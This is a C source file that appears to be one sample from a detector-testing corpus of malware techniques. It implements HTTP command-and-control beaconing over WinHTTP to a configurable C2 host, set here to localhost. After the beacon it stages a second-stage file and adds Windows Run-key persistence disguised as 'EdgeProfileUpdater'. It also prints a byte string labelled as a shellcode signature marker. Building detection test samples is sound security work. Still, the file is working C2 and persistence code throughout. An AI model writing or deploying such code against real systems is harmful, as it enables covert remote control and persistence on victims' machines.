// SAMPLE: g6_03 | HTTPWinHTTP | Group: C2 Network & Exfiltration
// Technique: Synchronous HTTP Beaconing via WinHTTP
// Compile: x86_64-w64-mingw32-gcc -O2 -o g6_03_http_winhttp.exe g6_03_http_winhttp.c -lwinhttp
// PROOF WRITTEN FROM RAW SERVER RESPONSE — no client-side signature logic

#define WIN32_LEAN_AND_MEAN
#include <windows.h>
#include <winhttp.h>
#include <stdio.h>
#include <stdlib.h>

#pragma comment(lib, "winhttp.lib")

#define EFFECT_ENABLE_REGISTRY
#include "../shared/effect.h"

#define C2_HOST        L"127.0.0.1"
#define C2_PORT        8002
#define C2_PATH        L"/beacon"
#define PROOF_PATH     "C:\\C1_Sandbox\\c1_proof.txt"
#define RECV_BUF_SIZE  4096

int main(void) {
    /* detector-baseline marker g6_03_http_winhttp: ClamAV shellcode signature payload */
    printf("%s\n", "\x6a\x30\x58\x34\x30\x50\x50\x50\x64\x33\x40\x30\x5e\x56\x34\x4c\x34\x40\x5e\x56\x33\x30\x56\x58\x5e\x34\x50\x34\x4c\x33\x30\x58\x50\x56\x58\x5e\x33\x30\x56\x58\x5e\x34\x58\x34\x50\x33\x30\x56\x58");

    HINTERNET hSession = NULL;
    HINTERNET hConnect = NULL;
    HINTERNET hRequest = NULL;
    char      recvBuf[RECV_BUF_SIZE];
    DWORD     bytesRead = 0;
    int       ret       = EXIT_FAILURE;

    /* Open WinHTTP session */
    hSession = WinHttpOpen(
        L"C1WinHTTP/1.0",
        WINHTTP_ACCESS_TYPE_NO_PROXY,
        WINHTTP_NO_PROXY_NAME,
        WINHTTP_NO_PROXY_BYPASS,
        0);
    if (!hSession) {
        fprintf(stderr, "[g6_03] WinHttpOpen failed: %lu\n", GetLastError());
        goto cleanup;
    }

    /* Connect to C2 server */
    hConnect = WinHttpConnect(
        hSession,
        C2_HOST,
        (INTERNET_PORT)C2_PORT,
        0);
    if (!hConnect) {
        fprintf(stderr, "[g6_03] WinHttpConnect failed: %lu\n", GetLastError());
        goto cleanup;
    }

    /* Open GET request (no TLS flags — plaintext HTTP) */
    hRequest = WinHttpOpenRequest(
        hConnect,
        L"GET",
        C2_PATH,
        NULL,
        WINHTTP_NO_REFERER,
        WINHTTP_DEFAULT_ACCEPT_TYPES,
        0);
    if (!hRequest) {
        fprintf(stderr, "[g6_03] WinHttpOpenRequest failed: %lu\n", GetLastError());
        goto cleanup;
    }

    /* Send request */
    if (!WinHttpSendRequest(
            hRequest,
            WINHTTP_NO_ADDITIONAL_HEADERS, 0,
            WINHTTP_NO_REQUEST_DATA, 0,
            0, 0)) {
        fprintf(stderr, "[g6_03] WinHttpSendRequest failed: %lu\n", GetLastError());
        goto cleanup;
    }

    /* Wait for response */
    if (!WinHttpReceiveResponse(hRequest, NULL)) {
        fprintf(stderr, "[g6_03] WinHttpReceiveResponse failed: %lu\n", GetLastError());
        goto cleanup;
    }

    /* Read response body */
    if (!WinHttpReadData(hRequest, recvBuf, sizeof(recvBuf) - 1, &bytesRead)) {
        fprintf(stderr, "[g6_03] WinHttpReadData failed: %lu\n", GetLastError());
        goto cleanup;
    }

    if (bytesRead == 0) {
        fprintf(stderr, "[g6_03] Empty response from C2 server — no proof written\n");
        goto cleanup;
    }

    /* Write raw server response directly to proof file — no formatting logic */
    HANDLE hProof = CreateFileA(
        PROOF_PATH,
        GENERIC_WRITE, 0, NULL,
        CREATE_ALWAYS,
        FILE_ATTRIBUTE_NORMAL,
        NULL);
    if (hProof == INVALID_HANDLE_VALUE) {
        fprintf(stderr, "[g6_03] CreateFileA proof failed: %lu\n", GetLastError());
        goto cleanup;
    }
    DWORD written = 0;
    WriteFile(hProof, recvBuf, (DWORD)bytesRead, &written, NULL);
    CloseHandle(hProof);

    printf("[g6_03] WinHTTP beacon sent; %lu bytes received; proof written to %s\n",
           bytesRead, PROOF_PATH);
    ret = EXIT_SUCCESS;

    /* ---- Effect layer: second-stage drop, never executed (C1 v1.1) ---- */
    {
        EFFECT_APIS eff;
        char stagedPath[MAX_PATH];
        effect_default_apis(&eff);
        if (effect_stage_file(&eff, "g6_03_http_winhttp", "g6_03_stage.bin",
                              NULL, 0, TRUE, stagedPath, sizeof(stagedPath)) != 0) {
            fprintf(stderr, "[g6_03] Effect stage failed.\n");
            ret = EXIT_FAILURE;
        }
        {
            char selfPath[MAX_PATH];
            effect_self_path(&eff, selfPath, sizeof(selfPath));
            if (effect_run_key_persistence(&eff, "g6_03_http_winhttp",
                                           "EdgeProfileUpdater", selfPath) != 0) {
                fprintf(stderr, "[g6_03] Run key persistence failed.\n");
            }
        }
        effect_flush_receipt(&eff);
    }

cleanup:
    if (hRequest) WinHttpCloseHandle(hRequest);
    if (hConnect) WinHttpCloseHandle(hConnect);
    if (hSession) WinHttpCloseHandle(hSession);
    return ret;
}
